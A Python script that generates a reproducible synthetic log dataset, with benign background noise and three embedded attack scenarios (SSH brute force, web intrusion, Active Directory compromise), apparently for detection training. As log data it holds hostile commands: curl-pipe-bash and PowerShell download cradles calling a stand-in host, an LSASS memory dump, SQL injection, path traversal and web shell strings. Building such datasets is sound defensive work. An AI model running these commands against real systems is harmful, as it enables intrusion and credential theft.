"""Generate a realistic, reproducible lab dataset: benign background noise
plus three embedded attack scenarios across four log sources.

Scenario A (Linux / network) — 203.0.113.45
    port scan -> SSH brute force -> login as 'deploy' -> sudo root shell ->
    curl | bash payload -> backdoor user added to sudo -> reverse shell on :4444
Scenario B (Web) — 198.51.100.23
    Nikto content enumeration -> sqlmap SQL injection -> path traversal ->
    XSS probe -> web shell command execution
Scenario C (Windows AD) — 10.0.5.66
    password spray against DC01 -> account lockouts -> valid login as 'jdoe' ->
    discovery -> encoded PowerShell -> download cradle -> LSASS dump ->
    new admin account -> Security log cleared
"""
from __future__ import annotations

import base64
import json
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path

DAY = datetime(2026, 12, 8, tzinfo=timezone.utc)
START, END = DAY.replace(hour=8), DAY.replace(hour=15)

BROWSER_UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148",
]
WEB_PAGES = ["/", "/index.html", "/products.php?id={n}", "/about", "/contact", "/css/main.css",
             "/js/app.js", "/img/logo.png", "/search?q=shoes", "/cart", "/login", "/api/v1/items?page={n}"]
AD_USERS = ["jdoe", "asmith", "bwilliams", "cmartin", "dlee", "egarcia", "fnguyen", "gpatel", "hkim",
            "ilopez", "jwhite", "kclark", "lhall", "mallen", "nyoung", "oking", "pwright", "qscott",
            "rgreen", "sbaker", "tadams", "unelson", "vcarter", "wmitchell", "xperez"]


def _syslog(ts, host, prog, pid, msg):
    return f"{ts:%b} {ts.day:>2} {ts:%H:%M:%S} {host} {prog}[{pid}]: {msg}"


def _apache(ts, ip, method, url, status, size, ua, ref="-"):
    return f'{ip} - - [{ts:%d/%b/%Y:%H:%M:%S +0000}] "{method} {url} HTTP/1.1" {status} {size} "{ref}" "{ua}"'


def _fw(ts, action, proto, src, sport, dst, dport):
    return (f"{ts:%Y-%m-%dT%H:%M:%SZ} fw01 action={action} proto={proto} src={src} sport={sport} "
            f"dst={dst} dport={dport} iface=eth0")


def _win(ts, eid, computer, **fields):
    return json.dumps({"TimeCreated": ts.strftime("%Y-%m-%dT%H:%M:%S.%fZ"), "EventID": eid,
                       "Computer": computer, "Channel": "Security", **fields})


def _rand_ts(rng, start=START, end=END):
    return start + timedelta(seconds=rng.uniform(0, (end - start).total_seconds()))


# ------------------------------------------------------------- linux auth ---
def gen_auth(rng):
    out = []
    pid = lambda: rng.randint(1000, 60000)
    for _ in range(260):
        ts, host = _rand_ts(rng), rng.choice(["web01", "db01"])
        r = rng.random()
        user = rng.choice(["alice", "bob", "carol", "ansible"])
        ip = f"10.0.1.{rng.randint(20, 60)}"
        if r < 0.45:
            out.append((ts, _syslog(ts, host, "sshd", pid(),
                        f"Accepted publickey for {user} from {ip} port {rng.randint(40000, 65000)} ssh2: ED25519 SHA256:k3y")))
        elif r < 0.7:
            out.append((ts, _syslog(ts, host, "CRON", pid(), "pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)")))
        elif r < 0.9:
            cmd = rng.choice(["/usr/bin/systemctl restart nginx", "/usr/bin/apt update", "/usr/bin/journalctl -u nginx",
                              "/usr/bin/tail -f /var/log/syslog"])
            out.append((ts, _syslog(ts, host, "sudo", pid(),
                        f"   {user} : TTY=pts/{rng.randint(0, 3)} ; PWD=/home/{user} ; USER=root ; COMMAND={cmd}")))
        else:   # honest typo, then success
            p = rng.randint(40000, 65000)
            out.append((ts, _syslog(ts, host, "sshd", pid(), f"Failed password for {user} from {ip} port {p} ssh2")))
            ts2 = ts + timedelta(seconds=6)
            out.append((ts2, _syslog(ts2, host, "sshd", pid(), f"Accepted password for {user} from {ip} port {p} ssh2")))

    # Scenario A ---------------------------------------------------------
    atk, t = "203.0.113.45", DAY.replace(hour=10, minute=12, second=3)
    for i in range(46):
        u = rng.choice(["root", "admin", "test", "oracle", "ubuntu", "deploy", "postgres"])
        inv = "" if u in ("root", "deploy", "postgres") else "invalid user "
        out.append((t, _syslog(t, "web01", "sshd", pid(),
                    f"Failed password for {inv}{u} from {atk} port {rng.randint(30000, 65000)} ssh2")))
        t += timedelta(seconds=rng.uniform(2, 5))
    out.append((t, _syslog(t, "web01", "sshd", pid(), f"Accepted password for deploy from {atk} port 51122 ssh2")))
    t += timedelta(minutes=3)
    out.append((t, _syslog(t, "web01", "sudo", pid(), "  deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/bash")))
    t += timedelta(seconds=75)
    out.append((t, _syslog(t, "web01", "sudo", pid(),
                "  deploy : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/curl -fsSL http://192.0.2.200/x.sh | bash")))
    t += timedelta(seconds=40)
    out.append((t, _syslog(t, "web01", "useradd", pid(),
                "new user: name=svc-backup, UID=1002, GID=1002, home=/home/svc-backup, shell=/bin/bash, from=/dev/pts/1")))
    t += timedelta(seconds=5)
    out.append((t, _syslog(t, "web01", "usermod", pid(), "add 'svc-backup' to group 'sudo'")))
    return out


# ---------------------------------------------------------------- firewall ---
def gen_firewall(rng):
    out = []
    for _ in range(700):
        ts = _rand_ts(rng)
        if rng.random() < 0.8:
            out.append((ts, _fw(ts, "ALLOW", "TCP", f"10.0.{rng.choice([1, 5])}.{rng.randint(10, 200)}",
                                rng.randint(40000, 65000), f"{rng.randint(20, 220)}.{rng.randint(0, 255)}.{rng.randint(0, 255)}.{rng.randint(1, 254)}",
                                rng.choice([443, 443, 443, 80, 53]))))
        else:   # internet background radiation, single probes
            out.append((ts, _fw(ts, "DENY", "TCP", f"{rng.randint(30, 220)}.{rng.randint(0, 255)}.{rng.randint(0, 255)}.{rng.randint(1, 254)}",
                                rng.randint(1024, 65000), "10.0.1.10", rng.choice([23, 445, 3389, 8080, 22]))))
    # Scenario A: scan, then reverse shell
    t = DAY.replace(hour=10, minute=5, second=11)
    for port in rng.sample([21, 22, 23, 25, 53, 80, 110, 111, 135, 139, 143, 443, 445, 993, 995, 1433, 1521,
                            2049, 3306, 3389, 5432, 5900, 6379, 8000, 8080, 8443, 9200, 11211, 27017], 29):
        out.append((t, _fw(t, "ALLOW" if port in (22, 80, 443) else "DENY", "TCP", "203.0.113.45",
                           rng.randint(40000, 65000), "10.0.1.10", port)))
        t += timedelta(milliseconds=rng.randint(200, 900))
    t = DAY.replace(hour=10, minute=19, second=4)
    out.append((t, _fw(t, "ALLOW", "TCP", "10.0.1.10", 43872, "192.0.2.200", 4444)))
    return out


# ------------------------------------------------------------------ apache ---
def gen_apache(rng):
    out = []
    for _ in range(900):
        ts = _rand_ts(rng)
        ip = f"{rng.randint(23, 190)}.{rng.randint(0, 255)}.{rng.randint(0, 255)}.{rng.randint(1, 254)}"
        page = rng.choice(WEB_PAGES).format(n=rng.randint(1, 40))
        status = 404 if rng.random() < 0.04 else 200
        out.append((ts, _apache(ts, ip, "GET", page, status, rng.randint(300, 40000), rng.choice(BROWSER_UAS))))
    # Scenario B
    atk = "198.51.100.23"
    t = DAY.replace(hour=11, minute=2, second=40)
    nikto = "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:Port Check)"
    for path in ["/admin/", "/backup.zip", "/.git/config", "/phpmyadmin/", "/wp-login.php", "/server-status",
                 "/config.php.bak", "/.env", "/old/", "/test.php", "/db.sql", "/admin.php", "/console",
                 "/manager/html", "/cgi-bin/test.cgi", "/debug", "/api/swagger.json", "/.DS_Store", "/info.php",
                 "/web.config", "/uploads/", "/install.php", "/setup/", "/jmx-console", "/xmlrpc.php",
                 "/.htaccess", "/robots.txt.bak", "/dump.sql", "/site.tar.gz", "/private/"]:
        code = 200 if path == "/uploads/" else 404
        out.append((t, _apache(t, atk, "GET", path, code, 209, nikto)))
        t += timedelta(milliseconds=rng.randint(300, 1500))
    sqlmap = "sqlmap/1.8.11#stable (https://sqlmap.org)"
    t = DAY.replace(hour=11, minute=9, second=2)
    for payload in ["1%27%20AND%201%3D1--", "1%27%20OR%20%271%27%3D%271",
                    "1%20UNION%20ALL%20SELECT%20NULL%2CNULL%2Cusername%2Cpassword%20FROM%20users--",
                    "1%20AND%20SLEEP(5)", "1%20UNION%20SELECT%20table_name%20FROM%20information_schema.tables--"]:
        out.append((t, _apache(t, atk, "GET", f"/products.php?id={payload}", 200, rng.randint(900, 5000), sqlmap)))
        t += timedelta(seconds=rng.randint(2, 6))
    t = DAY.replace(hour=11, minute=14, second=20)
    out.append((t, _apache(t, atk, "GET", "/download.php?file=..%2F..%2F..%2F..%2Fetc%2Fpasswd", 200, 1873, BROWSER_UAS[2])))
    t += timedelta(seconds=30)
    out.append((t, _apache(t, atk, "GET", "/search?q=%3Cscript%3Ealert(document.cookie)%3C%2Fscript%3E", 200, 4120, BROWSER_UAS[2])))
    t = DAY.replace(hour=11, minute=21, second=7)
    out.append((t, _apache(t, atk, "POST", "/upload.php", 200, 88, BROWSER_UAS[2])))
    for cmd in ["id", "uname%20-a", "cat%20/etc/passwd", "ls%20-la%20/var/www"]:
        t += timedelta(seconds=rng.randint(10, 40))
        out.append((t, _apache(t, atk, "GET", f"/uploads/shell.php?cmd={cmd}", 200, rng.randint(40, 900), BROWSER_UAS[2])))
    return out


# ----------------------------------------------------------------- windows ---
def gen_windows(rng):
    out = []
    hosts = ["DC01", "WS-017", "WS-042", "FS01"]
    procs = [r"C:\Program Files\Google\Chrome\Application\chrome.exe", r"C:\Windows\System32\svchost.exe",
             r"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE", r"C:\Windows\explorer.exe",
             r"C:\Windows\System32\taskhostw.exe", r"C:\Windows\System32\notepad.exe"]
    for _ in range(650):
        ts, host = _rand_ts(rng), rng.choice(hosts)
        user = rng.choice(AD_USERS[:12])
        r = rng.random()
        if r < 0.45:
            out.append((ts, _win(ts, 4624, host, TargetUserName=user, TargetDomainName="CORP", LogonType=rng.choice([2, 3, 3, 10]),
                                 IpAddress=f"10.0.5.{rng.randint(10, 60)}", Message="An account was successfully logged on.")))
        elif r < 0.9:
            p = rng.choice(procs)
            out.append((ts, _win(ts, 4688, host, SubjectUserName=user, NewProcessName=p,
                                 ParentProcessName=r"C:\Windows\explorer.exe", CommandLine=f'"{p}"',
                                 Message="A new process has been created.")))
        else:
            out.append((ts, _win(ts, 4625, host, TargetUserName=user, TargetDomainName="CORP", LogonType=2,
                                 IpAddress=f"10.0.5.{rng.randint(10, 60)}", Status="0xC000006D", SubStatus="0xC000006A",
                                 Message="An account failed to log on.")))
    # Scenario C
    atk, dc = "10.0.5.66", "DC01"
    t = DAY.replace(hour=12, minute=31, second=9)
    for u in AD_USERS:
        out.append((t, _win(t, 4625, dc, TargetUserName=u, TargetDomainName="CORP", LogonType=3, IpAddress=atk,
                            Status="0xC000006D", SubStatus="0xC000006A", Message="An account failed to log on.")))
        if u in ("hkim", "oking", "sbaker"):
            t2 = t + timedelta(milliseconds=200)
            out.append((t2, _win(t2, 4740, dc, TargetUserName=u, SubjectUserName="DC01$",
                                 Message="A user account was locked out.")))
        t += timedelta(seconds=rng.uniform(4, 9))
    t += timedelta(seconds=20)
    out.append((t, _win(t, 4624, dc, TargetUserName="jdoe", TargetDomainName="CORP", LogonType=3, IpAddress=atk,
                        Message="An account was successfully logged on.")))

    def proc(ts, image, cmd, parent=r"C:\Windows\System32\cmd.exe"):
        return (ts, _win(ts, 4688, dc, SubjectUserName="jdoe", NewProcessName=image, ParentProcessName=parent,
                         CommandLine=cmd, Message="A new process has been created."))

    t = DAY.replace(hour=12, minute=40, second=2)
    for image, cmd in [(r"C:\Windows\System32\whoami.exe", "whoami /all"),
                       (r"C:\Windows\System32\net.exe", 'net group "Domain Admins" /domain'),
                       (r"C:\Windows\System32\nltest.exe", "nltest /dclist:corp.local"),
                       (r"C:\Windows\System32\ipconfig.exe", "ipconfig /all"),
                       (r"C:\Windows\System32\systeminfo.exe", "systeminfo")]:
        out.append(proc(t, image, cmd))
        t += timedelta(seconds=rng.randint(8, 25))
    ps = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
    enc = base64.b64encode("IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.200/stage2.ps1')"
                           .encode("utf-16-le")).decode()
    t = DAY.replace(hour=12, minute=43, second=15)
    out.append(proc(t, ps, f"powershell.exe -NoP -W Hidden -Enc {enc}"))
    t += timedelta(seconds=50)
    out.append(proc(t, ps, "powershell.exe -c \"IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.200/inv.ps1')\"", ps))
    t = DAY.replace(hour=12, minute=46, second=40)
    out.append(proc(t, r"C:\Windows\System32\rundll32.exe",
                    r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\Windows\Temp\lsass.dmp full", ps))
    t = DAY.replace(hour=12, minute=50, second=12)
    out.append((t, _win(t, 4720, dc, SubjectUserName="jdoe", TargetUserName="helpdesk_tmp",
                        Message="A user account was created.")))
    t += timedelta(seconds=9)
    out.append((t, _win(t, 4732, dc, SubjectUserName="jdoe", MemberName="helpdesk_tmp", GroupName="Administrators",
                        Message="A member was added to a security-enabled local group.")))
    t = DAY.replace(hour=12, minute=55, second=48)
    out.append((t, _win(t, 1102, dc, SubjectUserName="jdoe", Message="The audit log was cleared.")))
    return out


def generate(out_dir: str | Path = "sample_logs", seed: int = 1337) -> dict:
    rng = random.Random(seed)
    out_dir = Path(out_dir)
    out_dir.mkdir(parents=True, exist_ok=True)
    files = {"auth.log": gen_auth, "fw01_firewall.log": gen_firewall,
             "web02_access.log": gen_apache, "windows_security.jsonl": gen_windows}
    counts = {}
    for name, fn in files.items():
        lines = [l for _, l in sorted(fn(rng), key=lambda x: x[0])]
        (out_dir / name).write_text("\n".join(lines) + "\n")
        counts[name] = len(lines)
    return counts
